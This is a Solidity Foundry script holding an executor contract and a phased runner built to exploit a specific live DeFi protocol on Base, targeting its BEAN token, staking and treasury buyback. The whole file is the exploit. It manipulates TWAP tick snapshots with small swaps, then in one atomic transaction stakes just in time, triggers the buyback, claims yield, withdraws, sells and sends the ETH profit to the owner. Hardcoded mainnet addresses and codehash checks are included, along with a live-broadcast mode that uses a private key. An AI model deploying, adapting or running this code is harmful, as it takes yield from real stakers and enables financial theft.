// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function roll(uint256 newHeight) external;
}

interface IERC20x {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IStaking {
    function deposit(uint256 amount) external payable;
    function withdraw(uint256 amount) external;
    function claimYield() external;
}
interface ITreasury {
    function executeBuyback() external;
    function receiveVault() external payable;
    function vaultedETH() external view returns (uint256);
    function buybackThreshold() external view returns (uint256);
    function canExecuteBuyback() external view returns (bool, string memory);
}
struct PoolKeyX { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct SwapParamsX { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
interface IPoolManagerX {
    function unlock(bytes calldata) external returns (bytes memory);
    function swap(PoolKeyX calldata key, SwapParamsX calldata params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}

/// @notice Executor holding the attacker's BEAN and executing v4 swaps plus the final atomic JIT+buyback+sell.
contract Ex316Executor {
    IPoolManagerX private constant PM = IPoolManagerX(0x498581fF718922c3f8e6A244956aF099B2652b2b);
    address private constant BEAN = 0x5c72992b83E74c4D5200A8E8920fB946214a5A5D;
    IStaking private constant STAKING = IStaking(0xfe177128Df8d336cAf99F787b72183D1E68Ff9c2);
    ITreasury private constant TREASURY = ITreasury(0x38F6E74148D6904286131e190d879A699fE3Aeb3);
    address private constant ETH = address(0);
    address public immutable owner;
    PoolKeyX private key = PoolKeyX({currency0: ETH, currency1: BEAN, fee: 10000, tickSpacing: 200, hooks: address(0)});

    event Bought(uint256 ethIn, uint256 beanOut);
    event Refreshed(uint256 ethIn, uint256 beanOut, uint256 blockNumber);
    event Attacked(uint256 profitBean, uint256 yieldDistributed, uint256 ethOut);

    constructor() { owner = msg.sender; }
    receive() external payable {}

    modifier onlyOwner() { require(msg.sender == owner, "not owner"); _; }

    function buy() external payable onlyOwner returns (uint256 beanOut) {
        require(msg.value > 0, "zero value");
        _requireSnapshotReady();
        beanOut = _buy(msg.value);
        emit Bought(msg.value, beanOut);
    }

    /// @notice Tiny BEAN buy that updates one Bean TWAP tick snapshot (requires >=6 blocks since last update).
    function refresh() external payable onlyOwner returns (uint256 beanOut) {
        require(msg.value > 0, "zero value");
        _requireSnapshotReady();
        beanOut = _buy(msg.value);
        emit Refreshed(msg.value, beanOut, block.number);
    }

    /// @notice Final atomic tx: tiny 5th snapshot refresh -> JIT stake -> executeBuyback -> claim -> withdraw -> sell -> owner ETH.
    function attack() external payable onlyOwner returns (uint256 profitBean, uint256 yieldDistributed, uint256 ethOut) {
        require(msg.value > 0, "tiny refresh value required");
        _requireSnapshotReady();
        _buy(msg.value);
        (bool can, string memory reason) = TREASURY.canExecuteBuyback();
        require(can, reason);
        uint256 principal = IERC20x(BEAN).balanceOf(address(this));
        require(principal > 0, "no BEAN");
        require(IERC20x(BEAN).approve(address(STAKING), type(uint256).max), "approve");
        uint256 dBefore = _totalDistributed();
        STAKING.deposit(principal);
        TREASURY.executeBuyback();
        STAKING.claimYield();
        STAKING.withdraw(principal);
        uint256 bal = IERC20x(BEAN).balanceOf(address(this));
        require(bal > principal, "no profit");
        profitBean = bal - principal;
        yieldDistributed = _totalDistributed() - dBefore;
        ethOut = _sell(bal);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "ETH transfer failed");
        emit Attacked(profitBean, yieldDistributed, ethOut);
    }

    /// @notice Owner rescue if final tx is abandoned; returns BEAN and ETH.
    function rescue() external onlyOwner {
        uint256 b = IERC20x(BEAN).balanceOf(address(this));
        if (b > 0) IERC20x(BEAN).transfer(owner, b);
        uint256 e = address(this).balance;
        if (e > 0) { (bool ok,) = owner.call{value: e}(""); require(ok, "eth rescue"); }
    }

    function preview() external view returns (bool can, string memory reason, uint256 beanBalance, uint256 ethBalance) {
        (can, reason) = TREASURY.canExecuteBuyback();
        beanBalance = IERC20x(BEAN).balanceOf(address(this));
        ethBalance = address(this).balance;
    }

    /// @dev Bean only updates its tick snapshot when block.number >= lastSnapshotBlock + 6.
    /// Reading max blockNumber from getTickHistory() guarantees this swap will update one snapshot.
    function _requireSnapshotReady() private view {
        (bool ok, bytes memory ret) = BEAN.staticcall(abi.encodeWithSelector(bytes4(0x97dd7560)));
        require(ok && ret.length >= 320, "snapshot read failed");
        uint256 maxB;
        assembly {
            let data := add(ret, 32)
            for { let i := 0 } lt(i, 5) { i := add(i, 1) } {
                let w := mload(add(data, add(32, mul(i, 64))))
                if gt(w, maxB) { maxB := w }
            }
        }
        require(block.number >= maxB + 6, "wait for >=6 blocks since last Bean snapshot update");
    }

    function _totalDistributed() private view returns (uint256) {
        (bool ok, bytes memory ret) = address(TREASURY).staticcall(abi.encodeWithSignature("totalDistributedToStakers()"));
        if (!ok) return 0;
        return abi.decode(ret, (uint256));
    }

    function _buy(uint256 amt) private returns (uint256 beanOut) {
        bytes memory res = PM.unlock(abi.encode(uint256(1), amt));
        beanOut = abi.decode(res, (uint256));
    }
    function _sell(uint256 amt) private returns (uint256 ethOut) {
        bytes memory res = PM.unlock(abi.encode(uint256(2), amt));
        ethOut = abi.decode(res, (uint256));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "only pool manager");
        (uint256 mode, uint256 amt) = abi.decode(data, (uint256, uint256));
        if (mode == 1) {
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            uint256 payEth = uint256(-(delta >> 128));
            uint256 outBean = uint256(int256(int128(delta)));
            PM.settle{value: payEth}();
            PM.take(BEAN, address(this), outBean);
            return abi.encode(outBean);
        } else {
            PM.sync(BEAN);
            IERC20x(BEAN).transfer(address(PM), amt);
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            uint256 outEth = uint256(delta >> 128);
            PM.settle();
            PM.take(ETH, address(this), outEth);
            return abi.encode(outEth);
        }
    }
}

/// @notice EX-316 phased runner / full dry-run.
/// Dry-run (default): PHASE=full runs the complete fork-proof at FORK_BLOCK (default 77031193), with a local-only
/// vault top-up via prank GridMining to simulate the threshold crossing. No transactions are broadcast.
/// Live: PHASE=deploy then PHASE=buy, PHASE=refresh (x3, each >=6 blocks apart), PHASE=attack (atomic).
/// Broadcasting requires CONFIRM_BROADCAST=YES and PRIVATE_KEY in env; EXECUTOR env for buy/refresh/attack.
contract Ex316Attack {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant BEAN = 0x5c72992b83E74c4D5200A8E8920fB946214a5A5D;
    address private constant STAKING = 0xfe177128Df8d336cAf99F787b72183D1E68Ff9c2;
    address private constant TREASURY_ADDR = 0x38F6E74148D6904286131e190d879A699fE3Aeb3;
    address private constant GRID = 0x9632495bDb93FD6B0740Ab69cc6c71C9c01da4f0;
    uint256 private constant PIN = 77031193;

    bytes32 private constant H_BEAN = 0xf7d8e38226380602727838c7bf9fa76140b64335d2370a8cb52c08d58661c0d5;
    bytes32 private constant H_STAKING = 0xde26afe45a6c006bb40e7f5ee0a6ae956aa0e064acbcec6e8d40817ab12a5c68;
    bytes32 private constant H_TREASURY = 0x9d1ca581ffc7f9b6f11849e5057f0e9987507827ad0007c898c69533169b0c8a;
    bytes32 private constant H_GRID = 0x90775b15b8b64e9f26b090f18bb697cf7cd04b67483e47ec50d55bdd9a2d6847;
    bytes32 private constant H_PM = 0x83b2af6e9f3158defc2811cbcb0db71ecf8b2ba2abea39c39e370ac5c6f43eb6;

    event Preflight(string key, uint256 value);
    event Result(string key, uint256 value);

    function _checkCode() internal view {
        require(BEAN.code.length > 0 && keccak256(BEAN.code) == H_BEAN, "Bean codehash changed");
        require(STAKING.code.length > 0 && keccak256(STAKING.code) == H_STAKING, "Staking codehash changed");
        require(TREASURY_ADDR.code.length > 0 && keccak256(TREASURY_ADDR.code) == H_TREASURY, "Treasury codehash changed");
        require(GRID.code.length > 0 && keccak256(GRID.code) == H_GRID, "GridMining codehash changed");
        require(address(0x498581fF718922c3f8e6A244956aF099B2652b2b).code.length > 0 && keccak256(address(0x498581fF718922c3f8e6A244956aF099B2652b2b).code) == H_PM, "PoolManager codehash changed");
    }

    function run() external {
        string memory phase = vm.envOr("PHASE", string("full"));
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string("NO"));
        bool live = keccak256(bytes(confirm)) == keccak256(bytes("YES"));
        bytes32 ph = keccak256(bytes(phase));

        if (!live) {
            string memory rpc = vm.envString("RPC_URL");
            uint256 forkBlock = vm.envOr("FORK_BLOCK", PIN);
            vm.createSelectFork(rpc, forkBlock);
            require(block.chainid == 8453, "wrong chain");
            _checkCode();
            if (ph == keccak256(bytes("full"))) {
                _dryRunFull();
            } else if (ph == keccak256(bytes("deploy"))) {
                address sender = vm.envOr("DRY_SENDER", address(0xBEEF));
                vm.deal(sender, 1 ether);
                vm.prank(sender);
                Ex316Executor exec = new Ex316Executor();
                emit Preflight("executor", uint160(address(exec)));
            } else {
                revert("dry-run supports PHASE=full or deploy; live phases require CONFIRM_BROADCAST=YES");
            }
        } else {
            require(keccak256(bytes(confirm)) == keccak256(bytes("YES")), "CONFIRM_BROADCAST=YES required");
            string memory liveRpc = vm.envString("RPC_URL");
            require(bytes(liveRpc).length > 0, "RPC_URL empty");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address sender = vm.addr(pk);
            require(block.chainid == 8453, "wrong chain");
            _checkCode();
            vm.startBroadcast(pk);
            if (ph == keccak256(bytes("deploy"))) {
                Ex316Executor exec = new Ex316Executor();
                emit Result("executor", uint160(address(exec)));
            } else {
                address execAddr = vm.envAddress("EXECUTOR");
                Ex316Executor exec = Ex316Executor(payable(execAddr));
                require(exec.owner() == sender, "EXECUTOR owner != sender");
                if (ph == keccak256(bytes("buy"))) {
                    uint256 amt = vm.envOr("BUY_ETH_WEI", uint256(0.32 ether));
                    require(amt > 0 && amt <= 0.33 ether, "BUY_ETH_WEI out of bounds (<=0.33 ETH)");
                    uint256 out = exec.buy{value: amt}();
                    emit Result("beanBought", out);
                } else if (ph == keccak256(bytes("refresh"))) {
                    uint256 amt = vm.envOr("REFRESH_WEI", uint256(1e12));
                    require(amt > 0 && amt <= 1e15, "REFRESH_WEI out of bounds");
                    uint256 out = exec.refresh{value: amt}();
                    emit Result("beanRefreshed", out);
                } else if (ph == keccak256(bytes("attack"))) {
                    uint256 amt = vm.envOr("REFRESH_WEI", uint256(1e12));
                    require(amt > 0 && amt <= 1e15, "REFRESH_WEI out of bounds");
                    (uint256 profitBean, uint256 ydist, uint256 ethOut) = exec.attack{value: amt}();
                    emit Result("profitBean", profitBean);
                    emit Result("yieldDistributed", ydist);
                    emit Result("ethOut", ethOut);
                } else {
                    revert("PHASE must be deploy|buy|refresh|attack when broadcasting");
                }
            }
            vm.stopBroadcast();
        }
    }

    function _dryRunFull() internal {
        address sender = address(0xBEEF);
        vm.deal(sender, 2 ether);
        uint256 buyEth = vm.envOr("BUY_ETH_WEI", uint256(0.32 ether));
        require(buyEth >= 0.01 ether && buyEth <= 0.33 ether, "BUY_ETH_WEI out of bounds");
        uint256 refreshWei = vm.envOr("REFRESH_WEI", uint256(1e12));
        uint256 startBal = sender.balance;

        vm.prank(sender);
        Ex316Executor exec = new Ex316Executor();
        vm.prank(sender);
        uint256 beanBought = exec.buy{value: buyEth}();
        emit Preflight("beanBought", beanBought);

        // buy updated snapshot #1; 3 refresh buys spaced 6 blocks -> 4 new / 1 old snapshot (buyback still blocked)
        for (uint256 i = 0; i < 3; i++) {
            vm.roll(block.number + 6);
            vm.prank(sender);
            exec.refresh{value: refreshWei}();
        }
        (bool canBefore, string memory reasonBefore) = ITreasury(TREASURY_ADDR).canExecuteBuyback();
        emit Preflight("canExecute_after_3_refreshes", canBefore ? 1 : 0);
        if (!canBefore) emit Preflight("reason_len", bytes(reasonBefore).length);

        // dry-run only: simulate natural threshold crossing by crediting GridMining vault (never done live)
        ITreasury tr = ITreasury(TREASURY_ADDR);
        uint256 v = tr.vaultedETH();
        uint256 thr = tr.buybackThreshold();
        if (v < thr) {
            uint256 delta = thr - v;
            vm.deal(GRID, delta);
            vm.prank(GRID);
            tr.receiveVault{value: delta}();
            emit Preflight("simulated_vault_topup_wei", delta);
        }

        vm.roll(block.number + 6);
        vm.prank(sender);
        (uint256 profitBean, uint256 ydist, uint256 ethOut) = exec.attack{value: refreshWei}();
        uint256 netEth = sender.balance - startBal;
        emit Result("profitBean", profitBean);
        emit Result("yieldDistributed", ydist);
        emit Result("ethOut", ethOut);
        emit Result("netEth", netEth);
        uint256 minNet = vm.envOr("MIN_NET_WEI", uint256(5e15));
        require(netEth >= minNet, "net below MIN_NET_WEI");
    }
}
